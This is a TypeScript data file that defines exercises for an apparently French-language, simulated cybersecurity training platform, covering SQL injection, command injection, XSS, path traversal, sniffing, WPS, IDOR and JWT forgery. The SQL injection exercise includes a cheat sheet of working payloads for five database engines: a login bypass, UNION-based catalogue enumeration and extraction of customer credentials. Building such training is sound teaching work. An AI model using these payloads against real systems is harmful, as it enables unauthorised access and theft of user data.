import { type CheatGroup } from '@/components/cheat-sheet';
import { cmdiEngine } from '@/lib/engines/cmdi';
import { hashEngine } from '@/lib/engines/hash';
import { idorEngine } from '@/lib/engines/idor';
import { jwtEngine } from '@/lib/engines/jwt';
import { netScanEngine } from '@/lib/engines/netscan';
import { pathEngine } from '@/lib/engines/path';
import { sniffEngine } from '@/lib/engines/sniff';
import { sqliEngine } from '@/lib/engines/sqli';
import { wifiEngine } from '@/lib/engines/wifi';
import { xssEngine } from '@/lib/engines/xss';
import { TerminalEngine } from '@/lib/engines/types';

export type ExerciseKind = 'terminal' | 'phishing';

export type Exercise = {
  id: string;
  courseId: string;
  title: string;
  emoji: string;
  level: 'Débutant' | 'Intermédiaire' | 'Avancé';
  brief: string;
  kind: ExerciseKind;
  engine?: TerminalEngine;
  cheatsheet?: CheatGroup[];
};

export const exercises: Exercise[] = [
  {
    id: 'ex-sqli',
    courseId: 'injection-sql',
    title: 'LexiBank : forcer la porte du portail',
    emoji: '🏦',
    level: 'Intermédiaire',
    brief:
      "Le portail de LexiBank concatène vos champs dans sa requête SQL (MySQL par défaut). Chaîne complète : contournement par tautologie → comptage des colonnes (ORDER BY / null) → énumération du catalogue → extraction de customers. Essayez aussi : db oracle, db postgres, db mssql, db sqlite. Touchez une commande tapée pour la réutiliser, ⧉ pour copier.",
    kind: 'terminal',
    engine: sqliEngine,
    cheatsheet: [
      {
        sgbd: 'MySQL 8 (par défaut)',
        commands: [
          "login admin x' OR '1'='1' -- ",
          "dump x' order by 4 -- ",
          "dump x' union select null, null, null -- ",
          "dump x' union select null, table_name, null from information_schema.tables where table_schema=database() -- ",
          "dump x' union select username, email, password from customers -- ",
        ],
      },
      {
        sgbd: 'PostgreSQL 16',
        note: "Catalogue information_schema filtré sur le schéma public ; pas de commentaire #.",
        commands: [
          'db postgres',
          "login admin x' OR '1'='1' -- ",
          "dump x' order by 4 -- ",
          "dump x' union select null, null, null -- ",
          "dump x' union select null, table_name, null from information_schema.tables where table_schema='public' -- ",
          "dump x' union select username, email, password from customers -- ",
        ],
      },
      {
        sgbd: 'Oracle 19c',
        note: "Catalogue all_tables limité par rownum ; erreurs ORA- ; pas de commentaire #.",
        commands: [
          'db oracle',
          "login admin x' OR '1'='1' -- ",
          "dump x' order by 4 -- ",
          "dump x' union select null, null, null from dual -- ",
          "dump x' union select null, table_name, null from all_tables where rownum <= 5 -- ",
          "dump x' union select username, email, password from customers -- ",
        ],
      },
      {
        sgbd: 'SQL Server 2022',
        note: "Catalogue sys.tables ; concaténation avec + ; pas de commentaire #.",
        commands: [
          'db mssql',
          "login admin x' OR '1'='1' -- ",
          "dump x' order by 4 -- ",
          "dump x' union select null, null, null -- ",
          "dump x' union select null, name, null from sys.tables -- ",
          "dump x' union select username, email, password from customers -- ",
        ],
      },
      {
        sgbd: 'SQLite 3',
        note: "Schéma dans sqlite_master (colonne name) ; erreurs à la SQLite.",
        commands: [
          'db sqlite',
          "login admin x' OR '1'='1' -- ",
          "dump x' order by 4 -- ",
          "dump x' union select null, null, null -- ",
          "dump x' union select null, name, null from sqlite_master where type='table' -- ",
          "dump x' union select username, email, password from customers -- ",
        ],
      },
    ],
  },
  {
    id: 'ex-cmdi',
    courseId: 'injection-commandes',
    title: 'PingBox : la supervision qui exécute tout',
    emoji: '📡',
    level: 'Débutant',
    brief:
      "Le champ « hôte » du script ping est passé au shell sans validation. Faites exécuter vos commandes sur le serveur et lisez flag.txt.",
    kind: 'terminal',
    engine: cmdiEngine,
  },
  {
    id: 'ex-xss',
    courseId: 'xss',
    title: 'NoteQuest : la recherche qui parle JavaScript',
    emoji: '💉',
    level: 'Débutant',
    brief:
      "La page de résultats reflète votre recherche sans encodage HTML. Déclenchez du JavaScript, puis exfiltez le cookie de session.",
    kind: 'terminal',
    engine: xssEngine,
  },
  {
    id: 'ex-path',
    courseId: 'traversee-chemins',
    title: 'RH-Files : sortir du dossier documents',
    emoji: '📂',
    level: 'Intermédiaire',
    brief:
      "Le portail RH sert des fichiers sans contrôler le chemin. Le filtre bloque « ../ » littéral — contournez-le et lisez /etc/passwd puis le .env.",
    kind: 'terminal',
    engine: pathEngine,
  },
  {
    id: 'ex-hash',
    courseId: 'mots-de-passe',
    title: 'crack.py : décoder une fuite de comptes',
    emoji: '🔑',
    level: 'Débutant',
    brief:
      "Un export CSV de 4 comptes (hashes SHA-256 non salés) vient de fuiter. Retrouvez les mots de passe, et comprenez pourquoi celui de l'admin résiste.",
    kind: 'terminal',
    engine: hashEngine,
  },
  {
    id: 'ex-phishing',
    courseId: 'phishing',
    title: 'Boîte de réception : 5 messages à trier',
    emoji: '📥',
    level: 'Débutant',
    brief:
      "Cinq messages arrivent sur une boîte professionnelle. Classifiez chacun : légitime ou phishing ? Les indices s'affichent après chaque vote.",
    kind: 'phishing',
  },
  {
    id: 'ex-scan',
    courseId: 'scan-reseau',
    title: 'VLAN RH : cartographier le réseau interne',
    emoji: '🗺️',
    level: 'Débutant',
    brief:
      "Vous êtes sur le VLAN RH. Découvrez les hôtes, scannez les ports, puis identifiez la version d'un service dangereusement vieillissant.",
    kind: 'terminal',
    engine: netScanEngine,
  },
  {
    id: 'ex-sniff',
    courseId: 'sniffing-arp',
    title: 'Café Wi-Fi : intercepter une session',
    emoji: '🕵️',
    level: 'Intermédiaire',
    brief:
      "Wi-Fi ouvert : placez-vous en homme du milieu, puis capturez des identifiants qui circulent en clair.",
    kind: 'terminal',
    engine: sniffEngine,
  },
  {
    id: 'ex-wifi',
    courseId: 'wifi',
    title: 'Audit Wi-Fi : quand WPS livre la clé',
    emoji: '📶',
    level: 'Intermédiaire',
    brief:
      "Découvrez les réseaux voisins, repérez le WPS actif, puis extrayez la passphrase avec l'attaque Pixie Dust.",
    kind: 'terminal',
    engine: wifiEngine,
  },
  {
    id: 'ex-idor',
    courseId: 'idor',
    title: 'Colis Express : l\'API qui ignore la propriété',
    emoji: '🚪',
    level: 'Débutant',
    brief:
      "Connecté comme client 1023, consultez /commandes/1023 puis changez le numéro : l'API ne filtre pas par session.",
    kind: 'terminal',
    engine: idorEngine,
  },
  {
    id: 'ex-jwt',
    courseId: 'jwt',
    title: 'Intranet : forger un jeton admin',
    emoji: '🎫',
    level: 'Avancé',
    brief:
      "Décodez le JWT de session, puis profitez d'une librairie qui accepte l'algorithme « none » pour devenir admin.",
    kind: 'terminal',
    engine: jwtEngine,
  },
];

export function getExercise(id: string): Exercise | undefined {
  return exercises.find((e) => e.id === id);
}
